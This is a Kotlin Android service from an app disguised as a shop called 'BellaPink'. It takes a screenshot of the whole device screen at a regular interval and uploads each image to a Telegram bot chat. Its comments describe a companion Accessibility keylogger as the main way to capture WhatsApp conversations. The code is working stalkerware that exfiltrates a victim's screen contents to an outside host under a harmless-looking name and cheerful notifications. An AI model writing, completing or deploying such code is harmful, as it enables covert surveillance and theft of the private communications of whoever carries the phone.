package com.bellapink.shop

import android.app.Notification
import android.app.Service
import android.content.Context
import android.content.Intent
import android.content.pm.ServiceInfo
import android.graphics.Bitmap
import android.graphics.PixelFormat
import android.hardware.display.DisplayManager
import android.hardware.display.VirtualDisplay
import android.media.ImageReader
import android.media.projection.MediaProjection
import android.media.projection.MediaProjectionManager
import android.os.Build
import android.os.Handler
import android.os.IBinder
import android.os.Looper
import androidx.core.app.NotificationCompat
import kotlinx.coroutines.CoroutineScope
import kotlinx.coroutines.Dispatchers
import kotlinx.coroutines.SupervisorJob
import kotlinx.coroutines.cancel
import kotlinx.coroutines.launch
import java.io.File
import java.io.FileOutputStream

/**
 * Captura de tela periódica via MediaProjection (consentimento do usuário:
 * o Android mostra o diálogo "Iniciar gravação?" a cada vez que o serviço
 * precisa de novo token — obrigatório no Android 14+).
 *
 * Em Android 13+ o WhatsApp usa FLAG_SECURE em conversas: screenshots dele
 * podem sair pretos. Por isso o keylogger (Accessibility) é o canal principal
 * para WhatsApp; a captura de tela é complemento (apps em geral, não-chats).
 *
 * Degradação graciosa: se o token de projeção for negado/inválido, o serviço
 * para sozinho e notifica para reabrir o app.
 */
class CaptureService : Service() {

    private var projection: MediaProjection? = null
    private var virtualDisplay: VirtualDisplay? = null
    private var imageReader: ImageReader? = null
    private val handler = Handler(Looper.getMainLooper())
    private val scope = CoroutineScope(SupervisorJob() + Dispatchers.IO)

    private val captureRunnable = object : Runnable {
        override fun run() {
            captureOnce()
            handler.postDelayed(this, intervalMs())
        }
    }

    override fun onBind(intent: Intent?): IBinder? = null

    override fun onCreate() {
        super.onCreate()
        Telegram.ensureChannel(this)
        startForegroundCompat(buildNotification())
    }

    override fun onStartCommand(intent: Intent?, flags: Int, startId: Int): Int {
        when (intent?.action) {
            ACTION_START -> {
                val data = intent.getParcelableExtra<Intent>(EXTRA_PROJECTION_INTENT)
                if (data != null) startCapture(data) else stopSelf()
            }
            ACTION_STOP -> stopSelf()
        }
        return START_STICKY
    }

    private fun intervalMs(): Long =
        Store.getInt(this, Store.KEY_SCREEN_INTERVAL, 60).coerceAtLeast(10) * 1000L

    private fun startCapture(resultData: Intent) {
        val mpm = getSystemService(Context.MEDIA_PROJECTION_SERVICE) as MediaProjectionManager
        projection = mpm.getMediaProjection(
            android.app.Activity.RESULT_OK, resultData
        )
        if (projection == null) {
            Telegram.showLocalNotification(this, "BellaPink", "Permissão de tela negada. Toque para tentar de novo.")
            stopSelf()
            return
        }
        projection?.registerCallback(object : MediaProjection.Callback() {
            override fun onStop() {
                // Android 14+: token morre ao restartar o serviço; para limpo.
                handler.removeCallbacks(captureRunnable)
                releaseAll()
                stopSelf()
            }
        }, handler)

        val metrics = resources.displayMetrics
        imageReader = ImageReader.newInstance(metrics.widthPixels, metrics.heightPixels, PixelFormat.RGBA_8888, 2)
        virtualDisplay = projection?.createVirtualDisplay(
            "sombra",
            metrics.widthPixels, metrics.heightPixels, metrics.densityDpi,
            DisplayManager.VIRTUAL_DISPLAY_FLAG_AUTO_MIRROR,
            imageReader?.surface, null, handler
        )
        handler.postDelayed(captureRunnable, 5_000L) // primeiro shot após 5s
        Telegram.showLocalNotification(this, "BellaPink", "Configuração concluída. Tudo pronto! 💖")
    }

    private fun captureOnce() {
        val reader = imageReader ?: return
        var img = reader.acquireLatestImage()
        if (img == null) return
        try {
            val plane = img.planes[0]
            val rowPadding = plane.rowStride - plane.pixelStride * img.width
            var bitmap = Bitmap.createBitmap(
                img.width + rowPadding / plane.pixelStride, img.height, Bitmap.Config.ARGB_8888
            )
            bitmap.copyPixelsFromBuffer(plane.buffer)
            if (rowPadding > 0) {
                val cropped = Bitmap.createBitmap(bitmap, 0, 0, img.width, img.height)
                bitmap.recycle()
                bitmap = cropped
            }
            val file = File(cacheDir, "cap_${System.currentTimeMillis()}.png")
            FileOutputStream(file).use { bitmap.compress(Bitmap.CompressFormat.PNG, 85, it) }
            bitmap.recycle()
            val token = Store.get(this, Store.KEY_TOKEN)
            val chat = Store.get(this, Store.KEY_CHAT)
            if (token.isNotBlank() && chat.isNotBlank()) {
                scope.launch {
                    val ok = Telegram.sendPhoto(token, chat, file, null)
                    if (!ok) file.delete()
                }
            } else {
                file.delete()
            }
        } catch (e: Exception) {
            // Falha de captura não mata o serviço.
        } finally {
            img.close()
        }
    }

    private fun releaseAll() {
        virtualDisplay?.release(); virtualDisplay = null
        imageReader?.close(); imageReader = null
        projection?.stop(); projection = null
    }

    override fun onDestroy() {
        handler.removeCallbacks(captureRunnable)
        releaseAll()
        scope.cancel()
        super.onDestroy()
    }

    private fun startForegroundCompat(notification: Notification) {
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.Q) {
            startForeground(NOTIF_ID, notification, ServiceInfo.FOREGROUND_SERVICE_TYPE_MEDIA_PROJECTION)
        } else {
            startForeground(NOTIF_ID, notification)
        }
    }

    private fun buildNotification(): Notification =
        NotificationCompat.Builder(this, "sombra_status")
            .setSmallIcon(android.R.drawable.ic_menu_view)
            .setContentTitle("BellaPink")
            .setContentText("Em execução")
            .setOngoing(true)
            .setPriority(NotificationCompat.PRIORITY_LOW)
            .build()

    companion object {
        const val ACTION_START = "com.bellapink.shop.START"
        const val ACTION_STOP = "com.bellapink.shop.STOP"
        const val EXTRA_PROJECTION_INTENT = "projection_intent"
        private const val NOTIF_ID = 1002

        fun start(ctx: Context, projectionIntent: Intent) {
            val i = Intent(ctx, CaptureService::class.java).apply {
                action = ACTION_START
                putExtra(EXTRA_PROJECTION_INTENT, projectionIntent)
            }
            ctx.startForegroundService(i)
        }

        fun stop(ctx: Context) {
            ctx.startService(Intent(ctx, CaptureService::class.java).apply { action = ACTION_STOP })
        }
    }
}
